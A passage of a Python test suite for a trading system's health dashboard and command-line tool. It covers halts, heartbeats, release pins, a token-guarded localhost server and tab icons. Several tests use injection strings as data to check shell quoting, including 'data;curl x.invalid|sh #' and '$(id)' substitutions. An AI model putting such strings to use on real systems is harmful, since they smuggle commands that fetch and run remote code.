    assert halt["command"] == f"ithildin halt explain --account {NAME} {seq}"
    confirm(journal, (seq - 2,), account=NAME)
    assert shown(store)["halts"]["open"] == []


def test_a_fill_in_dispute_is_an_open_halt_of_its_own_kind() -> None:
    store, journal = base()
    one = planned(1, 4)
    for made in (read(), decision(one), *route("PartlyFilled", one)):
        add(journal, made)
    seq = add(journal, disputed(fill("b1-f1", "b1", 3)))
    # An unmatched entry beside it keeps its own kind and reason.
    other = add(journal, unmatched_fill(fill("x::1", "x-1", 1)))
    halts = {halt["id"]: halt for halt in shown(store)["halts"]["open"]}
    assert {n: halt["kind"] for n, halt in halts.items()} == {
        str(seq): "fill in dispute",
        str(other): "unmatched entry",
    }
    assert halts[str(seq)]["command"] == f"ithildin halt explain --account {NAME} {seq}"
    assert ["in dispute" in json.dumps(halts[str(n)]) for n in (seq, other)] == [True, False]
    put(store, caps_key(NAME), no_blob_needed())
    add(journal, ClearEntry(str(seq), None, "looked at", BY))
    assert [halt["id"] for halt in shown(store)["halts"]["open"]] == [str(other)]


def test_the_lease_shows_its_holder() -> None:
    store, _ = base()
    expires = NOW + timedelta(seconds=30)
    held = Lease(
        1, "vm1", "boot1", "execution", 2, "h1", DIGEST, RUN, NOW, expires, None, 4, True, "h0", NOW
    )
    put(store, account_lease_key(NAME), encode(held))
    assert shown(store)["lease"] == {
        "state": "held",
        "run": RUN,
        "release": DIGEST,
        "restart_count": 2,
        "expires": "2026-12-01T20:00:30Z",
        "owed": True,
    }
    put(store, account_lease_key(NAME), b"{}")
    got = shown(store)
    assert got["lease"] == {"state": "unread"}
    assert got["unread"]


def test_page_claims_that_cannot_be_listed_read_as_not_known() -> None:
    store, _ = base()
    a_run(store)
    failing = Failing(store.blobs, "503 SlowDown", lists={pages_prefix("shadow", RUN)})
    got = account_health(failing, SHADOW, NOW)
    assert got["pages"] == {"known": False, "items": []}
    assert got["unread"]


def test_the_load_levels_monitoring_claimed_show_as_status_reads_them() -> None:
    store, _ = base()
    put(store, f"{load_prefix()}decisions-near/claim.json", b"{}")
    (claim,) = shown(store)["load"]["items"]
    assert (claim["parameter"], claim["level"]) == ("decisions", "near")


def test_an_order_not_yet_sent_does_not_wait_on_the_broker() -> None:
    store, journal = base()
    a_run(store)
    one = planned(1, 4, at=DECISION)
    ours = dataclasses.replace(decision(one, at=DECISION), deployment="shadow")
    for made in (read(), ours, *route("Approved", one)):
        add(journal, made)
    got = shown(store)
    (order,) = got["orders"]["items"]
    assert (order["state"], order["working"]) == ("Approved", False)
    assert not any(n["what"].startswith("Order ") for n in got["needs"])
    assert got["tiles"]["working"] == 0


def test_a_heartbeat_exactly_at_monitorings_bound_is_live() -> None:
    # Monitoring counts a beat as live while its age is at most the bound.
    store, _ = base()
    put(store, result_key("shadow", RUN, DECISION, "data"), result("data", None))
    beat = NOW - health.SUPERVISOR_LIMIT
    put(
        store,
        heartbeat_key("shadow", "supervisor", beat),
        encode(Heartbeat(1, "sup-1", beat, None)),
    )
    assert shown(store)["verdict"] == {"state": "ok", "words": "Trading"}


def test_a_heartbeat_or_ping_that_cannot_be_read_says_so() -> None:
    store, _ = base()
    put(store, result_key("shadow", RUN, DECISION, "data"), result("data", None))
    beat = NOW - timedelta(seconds=5)
    put(store, heartbeat_key("shadow", "supervisor", beat), b"not json")
    put(store, heartbeat_key("shadow", "monitoring", beat), b"not json")
    got = shown(store)
    assert got["beats"] == {"supervisor": {"unread": True}, "ping": {"unread": True}}
    words = "The supervisor's newest heartbeat could not be read, in an open run"
    assert got["verdict"] == {"state": "warn", "words": words}
    quiet, _ = base()
    put(quiet, result_key("shadow", RUN, DECISION, "data"), result("data", None))
    prefixes = {heartbeats_prefix("shadow", w) for w in ("supervisor", "monitoring")}
    got = account_health(Failing(quiet.blobs, "503 SlowDown", lists=prefixes), SHADOW, NOW)
    assert got["beats"] == {"supervisor": {"unread": True}, "ping": {"unread": True}}
    assert got["verdict"]["words"] == words


def test_a_strategys_off_switch_not_read_needs_a_look() -> None:
    store, _ = base()
    key = off_switch_key(NAME, "drill_rest")
    got = account_health(Failing(store.blobs, "503 SlowDown", gets={key}), SHADOW, NOW)
    what = "Strategy drill_rest's off switch not read, so execution halts it"
    assert any(n["what"] == what and n["sev"] == "warn" for n in got["needs"])


def test_a_pin_that_cannot_be_read_says_so() -> None:
    store, _ = base()
    key = release_pin_key()
    got = account_health(Failing(store.blobs, "503 SlowDown", gets={key}), SHADOW, NOW)
    assert got["pin"] == {"state": "unread"}
    assert got["unread"]


def test_a_stored_stage_name_reaches_a_command_only_quoted() -> None:
    # Any writer of the bucket names a stage in its key, so a pasted line runs nothing else.
    store, _ = base()
    stage = "data;curl x.invalid|sh #"
    # `result_key` refuses such a name, so the key is written as another writer could.
    key = f"runs/shadow/{RUN}/20261201T194000Z/{stage}/result.json"
    put(store, key, result("data", record("bad")))
    cell = shown(store)["run"]["decisions"][0]["cells"][stage]
    assert shlex.split(cell["command"]) == [
        "ithildin",
        "halt",
        "explain",
        "--account",
        NAME,
        f"shadow/{RUN}/20261201T194000Z/{stage}",
    ]
    assert reads._explain_result(SHADOW, RUN, "20261201T194000Z", "risk") == (
        f"ithildin halt explain --account {NAME} shadow/{RUN}/20261201T194000Z/risk"
    )


def test_status_says_each_load_claim_where_it_read_it() -> None:
    # A failed read of one claim's stored time falls between the claims around it.
    store, _ = base()
    for claim in ("decisions-near", "requests-near", "writes-near"):
        put(store, f"{load_prefix()}{claim}/claim.json", b"{}")
    failing = Failing(
        store.blobs, "503 SlowDown", heads={f"{load_prefix()}requests-near/claim.json"}
    )
    _, out, _ = run_on(failing, "status")
    said = [line for line in out if line.startswith(f"{NAME} load")]
    assert [line.split(" ")[1] for line in said] == ["load:", "load", "load:", "load:"]
    assert "requests-near" in said[1]
    assert "requests" in said[2] and "writes" in said[3]


def test_a_halted_run_copies_halt_explain_only_from_yesterday_on() -> None:
    # `halt explain` with no id reads runs from yesterday on, so a run that halted yesterday,
    # the one read the next morning, keeps its command, and one older copies `status`.
    store, _ = base()
    put(store, result_key("shadow", RUN, DECISION, "data"), result("data", None))
    put(store, run_halt_key("shadow", RUN), encode(RunHalt(1, "shadow", RUN, "a cap", NOW)))
    cap = CapReached(1, "shadow", RUN, "alpha", 4, 3, 0, 2, "it ended with status 1", NOW)
    put(store, run_cap_key("shadow", RUN, "alpha"), encode(cap))
    explain, status = f"ithildin halt explain --account {NAME}", f"ithildin status --account {NAME}"
    for days, explained in ((0, True), (1, True), (2, False), (4, False)):
        got = shown(store, NOW + timedelta(days=days))
        assert got["run"]["explained"] is explained, days
        run_need, cap_need = got["needs"][:2]
        assert (run_need["command"], cap_need["command"]) == (
            (explain, explain) if explained else (status, status)
        )
        assert ("older than yesterday" in run_need["what"]) is not explained
        assert (
            "the next session's start holds every strategy" in run_need["what"]
        ) is not explained
        assert ("refuses" in cap_need["what"]) is explained
        assert got["tiles"]["halts"] == 1


def test_the_loss_stop_figure_reads_as_execution_reads_the_stop() -> None:
    # Not fired, with the journal read: healthy. Not fired, with the journal unread: whether a
    # firing stands is not known. Not read at all: read as fired.
    store, _ = base()
    assert shown(store)["tiles"]["stop"] == "ok"
    journal = Failing(store.blobs, "503 SlowDown", lists={f"journal/{NAME}/"})
    got = account_health(journal, SHADOW, NOW)
    assert (got["stop"]["state"], got["tiles"]["stop"]) == ("not fired", "warn")
    key = loss_stop_key(NAME)
    stop = Failing(store.blobs, "503 SlowDown", gets={key}, heads={key})
    assert account_health(stop, SHADOW, NOW)["tiles"]["stop"] == "halt"


def test_the_order_figures_count_working_orders_and_each_state() -> None:
    store, journal = base()
    a_run(store)
    one, two = planned(1, 4, at=DECISION), planned(2, 3, at=DECISION)
    ours = dataclasses.replace(decision(one, two, at=DECISION), deployment="shadow")
    for made in (read(), ours, *route("Approved", one), *route("CancelSent", two)):
        add(journal, made)
    tiles = shown(store)["tiles"]
    assert tiles["working"] == 1
    assert sorted(tiles["by_state"]) == [["Approved", 1], ["CancelSent", 1]]


def test_the_drill_figure_counts_on_the_pin_only_where_the_pin_was_read() -> None:
    store, _ = base()
    other = "sha256:" + "b" * 64
    four = ((1, DIGEST, True), (2, DIGEST, False), (3, other, True), (4, other, False))
    for days, digest, held in four:
        at = NOW - timedelta(days=days)
        record = dataclasses.replace(drill(at, held=held), drill=f"d{days}", digest=digest)
        put(store, drill_record_key(f"d{days}", at), encode(record))
    got = shown(store)
    assert sorted((d["drill"], d["on_pin"]) for d in got["drills"]["items"]) == [
        ("d1", True),
        ("d2", True),
        ("d3", False),
        ("d4", False),
    ]
    # Only a drill that held, on the pin, counts, and only one that held on another release is
    # named apart.
    assert got["tiles"]["drills_held"] == 1
    assert got["tiles"]["drills_other"] == 1
    # No pin stored, and a pin that names no digest or a value that is no digest, leave the
    # count unknown too.
    for pin in (
        None,
        b'{"format": 1}',
        b'{"digest": ""}',
        b'{"digest": "latest"}',
        b'{"digest": "sha256:abc"}',
    ):
        if pin is None:
            del store.blobs[release_pin_key()]
        else:
            put(store, release_pin_key(), pin)
        got = shown(store)
        assert got["tiles"]["drills_held"] is None, pin
        assert got["tiles"]["drills_other"] is None, pin
        assert {d["on_pin"] for d in got["drills"]["items"]} == {None}
    unread = account_health(
        Failing(store.blobs, "503 SlowDown", gets={release_pin_key()}), SHADOW, NOW
    )
    assert unread["tiles"]["drills_held"] is None
    assert unread["tiles"]["drills_other"] is None
    assert {d["on_pin"] for d in unread["drills"]["items"]} == {None}


def test_a_page_claim_no_key_may_name_hides_nothing_else() -> None:
    store, _ = base()
    a_run(store)
    put(store, f"{pages_prefix('shadow', RUN)}a b/claim.json", b'{"reason": "x"}')
    got = shown(store)
    assert {p["page"]: p["sent"] for p in got["pages"]["items"]}["a b"] is False
    assert got["switch"] == {"state": "not pulled"}


def test_status_says_no_level_claimed_only_where_the_claims_were_listed() -> None:
    store, _ = base()
    _, out, _ = run_on(Failing(store.blobs, "503 SlowDown", lists={load_prefix()}), "status")
    assert not any("no level claimed" in line for line in out)
    _, out, _ = run_on(store, "status")
    assert any("no level claimed" in line for line in out)


def test_halt_explain_quotes_a_halts_name_from_a_key_in_the_line_it_prints() -> None:
    # Any writer of the bucket names an account halt in its key, so the pasted line runs
    # nothing else.
    store, _ = base()
    halted = result("execution", record("bad"))
    put(store, result_key("shadow", RUN, DECISION, "execution"), halted)
    # The second name holds a quote too, which a quote of the wrong kind lets the shell read.
    names = ["execution-$(id>x)-20261201T194000Z-1", "execution-a'$(id)-20261201T194000Z-2"]
    for name in names:
        put(store, f"{account_halts_prefix(NAME)}{name}.json", b"{}")
    _, out, _ = run_on(
        store, "halt", "explain", "--account", NAME, f"shadow/{RUN}/20261201T194000Z/execution"
    )
    said = [line for line in out if "$(id" in line]
    plain, quoted = sorted(said, key=lambda line: "a'" in line)
    assert plain.endswith(f"`ithildin halt explain --account {NAME} '{names[0]}'`")
    # The shell reads the second as one word: the name, its quote and `$(id)` all as text.
    assert quoted.endswith(f"--account {NAME} 'execution-a'\"'\"'$(id)-20261201T194000Z-2'`")
    assert shlex.split(quoted.rsplit("--account", 1)[1].strip("`")) == [NAME, names[1]]


def test_a_drill_whose_record_names_no_digest_is_not_known_to_be_on_the_pin() -> None:
    store, _ = base()
    at = NOW - timedelta(days=1)
    put(store, drill_record_key("d1", at), encode(dataclasses.replace(drill(at), digest="latest")))
    got = shown(store)
    assert [d["on_pin"] for d in got["drills"]["items"]] == [None]
    assert got["tiles"]["drills_held"] == 0
    # Nor is it known to be on another release.
    assert got["tiles"]["drills_other"] == 0


def test_the_release_line_says_whether_the_newest_run_ran_the_pin() -> None:
    store, _ = base()
    put(store, result_key("shadow", RUN, DECISION, "data"), result("data", None))
    assert shown(store)["run"]["on_pin"] is None
    start = SupervisorStart(1, "shadow", RUN, "boot1", 1, DIGEST, NOW)
    put(store, supervisor_start_key("shadow", RUN, "boot1", 1), encode(start))
    assert shown(store)["run"]["on_pin"] is True
    # A run restarted on another release ran the pin if either of its releases is the pin.
    later = SupervisorStart(1, "shadow", RUN, "boot2", 1, "sha256:" + "d" * 64, NOW)
    put(store, supervisor_start_key("shadow", RUN, "boot2", 1), encode(later))
    # A restart on the same release lists it once.
    again = SupervisorStart(1, "shadow", RUN, "boot1", 2, DIGEST, NOW)
    put(store, supervisor_start_key("shadow", RUN, "boot1", 2), encode(again))
    assert shown(store)["run"]["releases"] == [DIGEST, later.release]
    assert shown(store)["run"]["on_pin"] is True
    put(store, release_pin_key(), json.dumps({"digest": "sha256:" + "c" * 64}).encode())
    assert shown(store)["run"]["on_pin"] is False
    for pin in (b'{"format": 1}', b'{"digest": "latest"}', b'{"digest": "sha256:abc"}'):
        put(store, release_pin_key(), pin)
        assert shown(store)["run"]["on_pin"] is None
    # A start that names no digest leaves the run's release unknown too.
    put(store, release_pin_key(), json.dumps({"digest": DIGEST}).encode())
    odd = SupervisorStart(1, "shadow", RUN, "boot3", 1, "latest", NOW)
    put(store, supervisor_start_key("shadow", RUN, "boot3", 1), encode(odd))
    assert shown(store)["run"]["on_pin"] is None


# One board of every environment


class Counted:
    """The tools each account is read with, counting how often each account's are made."""

    def __init__(self, stores: dict[str, Memory], refused: set[str] = frozenset()) -> None:
        self.stores = {name: ReadOnly(store.blobs) for name, store in stores.items()}
        self.refused, self.made = refused, {name: 0 for name in stores}

    def __call__(self, place: object) -> Tools:
        name = place.name  # type: ignore[attr-defined]
        if name in self.refused:
            raise Unreachable(f"{name}: profile ithildin-x is not signed in")
        self.made[name] += 1
        return Tools(self.stores[name], no_caller, NoGitHub(), lambda: NOW, WRITER)


def test_an_account_not_reached_blanks_only_its_own_tab() -> None:
    shadow, _ = base()
    readers = Counted({NAME: shadow, "paper1": Memory()}, refused={"paper1"})
    got = Board(readers, lambda: NOW, (SHADOW, PAPER)).read()
    by = {e["environment"]: e["accounts"] for e in got["environments"]}
    assert [e["environment"] for e in got["environments"]] == ["shadow", "paper", "live"]
    assert by["shadow"][0]["account"] == NAME
    assert "verdict" in by["shadow"][0]
    assert by["paper"] == [
        {
            "environment": "paper",
            "account": "paper1",
            "unopened": "not reached: paper1: profile ithildin-x is not signed in",
        }
    ]
    assert by["live"] == [{"environment": "live", "account": None}]
    assert got["refresh"] == dashboard.REFRESH


def test_a_session_is_kept_until_its_age_and_opened_again_after_a_failed_read() -> None:
    shadow, _ = base()
    readers = Counted({NAME: shadow})
    now = [NOW]
    board = Board(readers, lambda: now[0], (SHADOW,))
    board.read()
    board.read()
    assert readers.made[NAME] == 1
    now[0] = NOW + timedelta(minutes=45)
    board.read()
    assert readers.made[NAME] == 2
    put(readers.stores[NAME], result_key("shadow", RUN, DECISION, "data"), b"not json")
    board.read()
    board.read()
    assert readers.made[NAME] == 3


def test_a_fault_of_the_tools_own_shows_in_its_tab_as_one_line() -> None:
    def broken(place: object) -> Tools:
        raise KeyError("boom")

    got = Board(broken, lambda: NOW, (SHADOW,)).read()
    assert got["environments"][0]["accounts"][0]["unopened"] == "failed: KeyError: 'boom'"


# The server


@pytest.fixture
def served() -> Iterator[tuple[int, str]]:
    shadow, _ = base()
    board = Board(Counted({NAME: shadow}), lambda: NOW, (SHADOW,))
    token = "tok-en"
    server = dashboard._Server(("127.0.0.1", 0), dashboard._handler(board, token))
    port = server.server_address[1]
    server.allowed_host = f"127.0.0.1:{port}"
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()
    try:
        yield port, token
    finally:
        server.shutdown()
        server.server_close()


def ask(port: int, path: str, host: str | None = None) -> http.client.HTTPResponse:
    link = http.client.HTTPConnection("127.0.0.1", port, timeout=10)
    link.putrequest("GET", path, skip_host=True)
    link.putheader("Host", host or f"127.0.0.1:{port}")
    link.endheaders()
    return link.getresponse()


def test_the_server_answers_only_its_own_host_with_the_token(served: tuple[int, str]) -> None:
    port, token = served
    assert ask(port, "/").status == 403
    assert ask(port, "/?t=wrong").status == 403
    assert ask(port, f"/?t={token}", host=f"evil.example:{port}").status == 403
    assert ask(port, f"/?t={token}", host=f"localhost:{port}").status == 403
    assert ask(port, f"/nothing?t={token}").status == 404
    page = ask(port, f"/?t={token}")
    assert page.status == 200
    body = page.read().decode()
    assert f"app.js?t={token}" in body and "{token}" not in body


def test_a_token_outside_ascii_is_refused(served: tuple[int, str]) -> None:
    port, _ = served
    assert ask(port, "/?t=%C3%A9").status == 403


def test_every_answer_carries_the_content_policy(served: tuple[int, str]) -> None:
    port, token = served
    policy = "default-src 'self'; base-uri 'none'; form-action 'none'; frame-ancestors 'none'"
    want = {
        "Content-Security-Policy": policy,
        "X-Content-Type-Options": "nosniff",
        "Referrer-Policy": "no-referrer",
        "Cache-Control": "no-store",
    }
    for path in ("/", "/app.js", "/app.css", *(f"/{n}" for n in ICONS), "/health.json", "/nothing"):
        answer = ask(port, f"{path}?t={token}")
        assert {name: answer.getheader(name) for name in want} == want
    refused = ask(port, "/")
    assert {name: refused.getheader(name) for name in want} == want
    # The token sits in the page's address, so the page sends no referrer either.
    page = dashboard._PAGE.joinpath("index.html").read_text()
    assert '<meta name="referrer" content="no-referrer">' in page


def test_the_health_answer_is_the_boards_reading(served: tuple[int, str]) -> None:
    port, token = served
    answer = ask(port, f"/health.json?t={token}")
    assert answer.getheader("Content-Type") == "application/json"
    got = json.loads(answer.read())
    assert got["environments"][0]["accounts"][0]["account"] == NAME


def test_the_page_loads_nothing_from_another_address() -> None:
    page = dashboard._PAGE
    for name in ("index.html", "app.js", "app.css"):
        text = page.joinpath(name).read_text()
        assert "http://" not in text and "https://" not in text and "//cdn" not in text
        assert " style=" not in text and "onclick" not in text
    assert "<script>" not in page.joinpath("index.html").read_text()


# The tab icon


ICONS = ("icon.ico", "icon-ok.ico", "icon-warn.ico", "icon-halt.ico")
ROOT = dashboard._PAGE.parents[4]
TITLE = "Ithildin Environment Health"
# A reading time no run of these tests reaches, so a reading made at it never turns stale.
LATER = "2999-01-01T00:00:00Z"


def test_each_tab_icon_is_served_with_the_token_and_its_own_bytes(
    served: tuple[int, str],
) -> None:
    port, token = served
    for name in ICONS:
        assert ask(port, f"/{name}").status == 403
        assert ask(port, f"/{name}?t={token}", host=f"evil.example:{port}").status == 403
        answer = ask(port, f"/{name}?t={token}")
        assert (answer.status, answer.getheader("Content-Type")) == (200, "image/x-icon")
        assert answer.read() == (dashboard._PAGE / name).read_bytes()
    page = ask(port, f"/?t={token}").read().decode()
    assert f'<link rel="icon" href="icon.ico?t={token}" id="icon">' in page
    # The title is plain until the first reading arrives.
    assert f"<title>{TITLE}</title>" in page


def test_the_plain_tab_icon_is_the_build_boards() -> None:
    board = ROOT / ".github" / "board" / "favicon.ico"
    assert (dashboard._PAGE / "icon.ico").read_bytes() == board.read_bytes(), (
        "the board's icon changed: run `uv run scripts/dashboard_icons.py`"
    )


def _frames(data: bytes) -> dict[int, list[bytes]]:
    """Each frame of an icon file, by size, as rows of RGBA bytes, read with the standard library.

    The script writes each frame as an 8-bit RGBA PNG, which is all this reads. A filter byte
    outside PNG's five refuses, though no committed icon holds one, so no test reaches that. No
    pixel the tests read depends on the Average or Paeth branch, so a fault there would pass
    them. Every pixel of the committed icons matched Pillow's reading when this was written.
    """
    out: dict[int, list[bytes]] = {}
    assert data[:4] == b"\x00\x00\x01\x00"
    for i in range(int.from_bytes(data[4:6], "little")):
        entry = data[6 + 16 * i : 22 + 16 * i]
        size, at = int.from_bytes(entry[8:12], "little"), int.from_bytes(entry[12:16], "little")
        png = data[at : at + size]
        assert png[:8] == b"\x89PNG\r\n\x1a\n"
        pos, packed, width, height = 8, b"", 0, 0
        while pos < len(png):
            n = int.from_bytes(png[pos : pos + 4], "big")
            kind, body = png[pos + 4 : pos + 8], png[pos + 8 : pos + 8 + n]
            pos += 12 + n
            if kind == b"IHDR":
                width, height = int.from_bytes(body[:4], "big"), int.from_bytes(body[4:8], "big")
                assert (body[8], body[9], body[12]) == (8, 6, 0)
            elif kind == b"IDAT":
                packed += body
        raw, stride, rows, prev, p = zlib.decompress(packed), width * 4, [], bytearray(width * 4), 0
        for _ in range(height):
            kind_of, line = raw[p], bytearray(raw[p + 1 : p + 1 + stride])
            p += 1 + stride
            for x in range(stride):
                a, b = line[x - 4] if x >= 4 else 0, prev[x]
                c = prev[x - 4] if x >= 4 else 0
                if kind_of == 1:
                    line[x] = (line[x] + a) & 255
                elif kind_of == 2:
                    line[x] = (line[x] + b) & 255
                elif kind_of == 3:
                    line[x] = (line[x] + (a + b) // 2) & 255
                elif kind_of == 4:
                    pa, pb, pc = abs(b - c), abs(a - c), abs(a + b - 2 * c)
                    near = a if pa <= pb and pa <= pc else b if pb <= pc else c
                    line[x] = (line[x] + near) & 255
                else:
                    assert kind_of == 0, f"filter {kind_of} is not a PNG filter"
            rows.append(bytes(line))
            prev = line
        out[width] = rows
    return out


def _dark(variable: str) -> tuple[int, int, int]:
    css = dashboard._PAGE.joinpath("app.css").read_text()
    found = re.search(rf"--{variable}:light-dark\(#[0-9a-f]{{6}},#([0-9a-f]{{6}})\)", css)
    assert found is not None
    return tuple(bytes.fromhex(found.group(1)))  # type: ignore[return-value]


def test_each_committed_icons_dot_is_the_colour_the_page_gives_its_verdict_in_dark_mode() -> None:
    colours = {"ok": _dark("good"), "warn": _dark("warn"), "halt": _dark("crit")}
    for name, want in [("icon.ico", None)] + [(f"icon-{v}.ico", c) for v, c in colours.items()]:
        frames = _frames((dashboard._PAGE / name).read_bytes())
        assert sorted(frames) == [16, 32, 48]
        for size, rows in frames.items():
            # The dot's centre sits at 0.78 of each side, in the lower right corner.
            at = int(size * 0.78)
            pixel = tuple(rows[at][4 * at : 4 * at + 3])
            if want is None:
                assert pixel not in colours.values(), (name, size)
            else:
                assert pixel == want, (name, size)


# What the page script picks for the tab, run under Node with the page's own app.js. Each case
# sets a reading, or what a refresh's fetch answers, runs one of the page's entry points, and
# records the icon's address and the title.
_HARNESS = r"""
const vm = require('vm'), fs = require('fs');
const src = fs.readFileSync(process.argv[1], 'utf8');
const cases = JSON.parse(fs.readFileSync(0, 'utf8'));
const el = () => ({attrs: {}, getAttribute(k) { return this.attrs[k] ?? null; },
  setAttribute(k, v) { this.attrs[k] = v; }, innerHTML: '', textContent: '', style: {},
  classList: {toggle() {}}, querySelectorAll() { return []; }});
const els = {icon: el(), tabs: el(), view: el(), stamp: el(), tip: el()};
const doc = {title: '', body: el(), getElementById: id => els[id], addEventListener() {}};
const ctx = {document: doc, location: {search: '?t=tok%20en', hash: ''}, setInterval() {},
  setTimeout() {}, clearTimeout() {}, addEventListener() {}, URLSearchParams, Intl, Date,
  AbortController, innerWidth: 1000, navigator: {},
  fetch: async () => { throw new Error('down'); }};
vm.createContext(ctx);
vm.runInContext(src, ctx);
vm.runInContext('var realRender = render;', ctx);
(async () => {
  const out = {};
  for (const [name, c] of Object.entries(cases)) {
    els.icon.attrs.href = 'icon.ico?t=tok%20en';
    doc.title = '';
    ctx.c = c;
    ctx.fetch = c.answer
      ? async () => ({ok: true, json: async () => c.answer})
      : async () => { throw new Error('down'); };
    await vm.runInContext(`(async () => {
      DATA = c.data; OLD = c.old;
      if (c.via === 'refresh') await refresh();
      else if (c.via === 'mark, then refresh') { mark(); await refresh(); }
      else if (c.via === 'render') render();
      else if (c.via === 'age') { render = () => mark(); age(); render = realRender; }
      else mark();
    })()`, ctx);
    out[name] = {href: els.icon.getAttribute('href'), title: doc.title};
  }
  process.stdout.write(JSON.stringify(out));
})();
"""


def _account(environment: str, state: str | None) -> dict[str, object]:
    if state is None:
        return {"environment": environment, "account": None}
    if state == "unopened":
        return {"environment": environment, "account": "a1", "unopened": "not reached: x"}
    return {
        "environment": environment,
        "account": "a1",
        "verdict": {"state": state, "words": "w"},
        "read_at": "2026-12-14T00:00:00Z",
    }


def _reading(
    shadow: str | None, paper: str | None, read_at: str = "2026-12-14T00:00:00Z"
) -> object:
    places = (("shadow", shadow), ("paper", paper), ("live", None))
    return {
        "read_at": read_at,
        "refresh": 60,
        "environments": [{"environment": e, "accounts": [_account(e, s)]} for e, s in places],
    }


@pytest.mark.skipif(
    shutil.which("node") is None and not os.environ.get("CI"),
    reason="Node is not installed here, and CI runs it",
)
def test_the_tab_shows_the_worst_verdict_across_every_environment() -> None:
    cases = {
        "healthy": {"data": _reading("ok", None), "old": False},
        "a look beats healthy": {"data": _reading("ok", "warn"), "old": False},
        "a halt on paper beats a look on shadow": {"data": _reading("warn", "halt"), "old": False},
        "an account not reached needs a look": {"data": _reading("unopened", "ok"), "old": False},
        "a stale healthy reading needs a look": {"data": _reading("ok", "ok"), "old": True},
        "a stale halt stays halted": {"data": _reading("halt", "ok"), "old": True},
        "no account anywhere": {"data": _reading(None, None), "old": False},
        "render marks the tab": {"data": _reading("unopened", None), "old": False, "via": "render"},
        "a reading turning stale marks the tab": {
            "data": _reading("ok", None, read_at="2000-01-01T00:00:00Z"),
            "old": False,
            "via": "age",
        },
        "a first refresh that failed": {"data": None, "old": False, "via": "refresh"},
        "a later refresh that failed keeps the verdict": {
            "data": _reading("ok", None, read_at=LATER),
            "old": False,
            "via": "mark, then refresh",
        },
        "a failed refresh on a stale reading marks the tab": {
            "data": _reading("unopened", None, read_at="2000-01-01T00:00:00Z"),
            "old": False,
            "via": "refresh",
        },
        "a refresh that answers marks the tab": {
            "data": None,
            "old": False,
            "via": "refresh",
            "answer": _reading("unopened", None, read_at=LATER),
        },
    }
    ran = subprocess.run(
        ["node", "-e", _HARNESS, str(dashboard._PAGE / "app.js")],
        input=json.dumps(cases),
        capture_output=True,
        text=True,
        timeout=30,
        check=True,
    )
    got = json.loads(ran.stdout)
    token = "?t=tok%20en"
    expected = {
        "healthy": ("icon-ok.ico", f"Healthy · {TITLE}"),
        "a look beats healthy": ("icon-warn.ico", f"Needs a look · {TITLE}"),
        "a halt on paper beats a look on shadow": ("icon-halt.ico", f"Halted · {TITLE}"),
        "an account not reached needs a look": ("icon-warn.ico", f"Needs a look · {TITLE}"),
        "a stale healthy reading needs a look": ("icon-warn.ico", f"Needs a look · {TITLE}"),
        "a stale halt stays halted": ("icon-halt.ico", f"Halted · {TITLE}"),
        "no account anywhere": ("icon.ico", TITLE),
        "render marks the tab": ("icon-warn.ico", f"Needs a look · {TITLE}"),
        "a reading turning stale marks the tab": ("icon-warn.ico", f"Needs a look · {TITLE}"),
        "a first refresh that failed": ("icon.ico", f"Not read · {TITLE}"),
        "a later refresh that failed keeps the verdict": ("icon-ok.ico", f"Healthy · {TITLE}"),
        "a failed refresh on a stale reading marks the tab": (
            "icon-warn.ico",
            f"Needs a look · {TITLE}",
        ),
        "a refresh that answers marks the tab": ("icon-warn.ico", f"Needs a look · {TITLE}"),
    }
    assert got == {k: {"href": f + token, "title": t} for k, (f, t) in expected.items()}


# The command


@pytest.mark.parametrize("port", ["8123", "0", "65535"])
def test_the_command_serves_the_board_on_the_port_given(port: str) -> None:
    seen: list[int] = []

    def serving(board: Board, port: int, say: object) -> None:
        seen.append(port)

    out, err = io.StringIO(), io.StringIO()
    code = ithildin.main(["dashboard", "--port", port], serving=serving, out=out, err=err)
    assert (code, seen) == (ithildin.DONE, [int(port)])


def test_serve_binds_to_this_machine_alone_and_says_its_address_with_a_long_token(
    monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    shadow, _ = base()
    board = Board(Counted({NAME: shadow}), lambda: NOW, (SHADOW,))
    bound: list[tuple[str, int]] = []

    def once(self: dashboard._Server) -> None:
        bound.append(self.server_address[:2])
        self.handle_request()
        raise KeyboardInterrupt

    monkeypatch.setattr(dashboard._Server, "serve_forever", once)
    said: list[str] = []
    opened = threading.Event()

    def say(line: str) -> None:
        said.append(line)
        opened.set()

    thread = threading.Thread(target=dashboard.serve, args=(board, 0, say))
    thread.start()
    assert opened.wait(10)
    address = said[0].split()[2]
    port = int(address.split(":")[2].split("/")[0])
    token = address.split("?t=")[1]
    assert len(token) >= 32
    assert ask(port, f"/?t={token}").status == 200
    thread.join(10)
    assert bound == [("127.0.0.1", port)]
    assert said == [
        f"dashboard: open http://127.0.0.1:{port}/?t={token} and stop it with Ctrl-C",
        "dashboard: stopped",
    ]
    # Nothing is logged, since each request's address carries the token.
    assert capsys.readouterr().err == ""


def test_serve_refuses_a_port_that_is_taken() -> None:
    board = Board(Counted({}), lambda: NOW, ())
    taken = dashboard._Server(("127.0.0.1", 0), dashboard._handler(board, "t"))
    try:
        with pytest.raises(dashboard.Unservable):
            dashboard.serve(board, taken.server_address[1], print)
    finally:
        taken.server_close()


def test_the_command_reads_with_the_sessions_that_can_only_read() -> None:
    boards: list[Board] = []

    def serving(board: Board, port: int, say: object) -> None:
        boards.append(board)

    code = ithildin.main(["dashboard"], serving=serving, out=io.StringIO(), err=io.StringIO())
    assert code == ithildin.DONE
    (board,) = boards
    assert board.readers is ithildin._readers


def test_the_readers_open_each_session_under_the_reading_policy(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    policies: list[str] = []

    def of_profile(profile: str, region: str, policy: str, session: str) -> object:
        policies.append(policy)
        raise ithildin.NoProfile(profile)

    monkeypatch.setattr(ithildin, "profile_source", lambda profile: None)
    monkeypatch.setattr(ithildin, "of_profile", of_profile)
    with pytest.raises(Unreachable):
        ithildin._readers(SHADOW)
    assert policies == [ithildin._read_policy(SHADOW.bucket)]


def test_a_port_that_cannot_be_served_refuses_in_one_line() -> None:
    def serving(board: Board, port: int, say: object) -> None:
        raise dashboard.Unservable("OSError: Address already in use")

    out, err = io.StringIO(), io.StringIO()
    code = ithildin.main(["dashboard", "--port", "8123"], serving=serving, out=out, err=err)
    assert code == ithildin.REFUSED
    lines = err.getvalue().splitlines()
    assert len(lines) == 1
    assert "port 8123" in lines[0] and "Address already in use" in lines[0]


@pytest.mark.parametrize("port", ["-1", "65536", "http"])
